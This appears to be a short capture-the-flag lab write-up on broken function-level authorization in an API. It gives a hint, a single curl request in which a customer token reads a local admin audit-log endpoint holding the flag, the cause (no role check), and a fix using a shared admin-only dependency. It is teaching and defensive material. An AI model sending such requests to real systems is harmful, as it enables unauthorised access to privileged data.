# API5: Broken Function Level Authorization

**Hint:** Admin features usually live under predictable paths. Check `/docs`.

## Exploit

```bash
curl -s http://127.0.0.1:8000/api/v2/admin/audit-log -H "Authorization: Bearer $T"
```

A customer token reads the admin audit log, which contains the flag.

## Why it works

The endpoint requires a valid token, but never checks the caller's role. Hiding admin features in the
interface isn't access control: the API is what decides.

## Fix

`routes/business.py`, `require_admin()`: a dependency that refuses with `403` unless `role == "admin"`.
Putting the check in one shared dependency means a new admin route can't forget it.
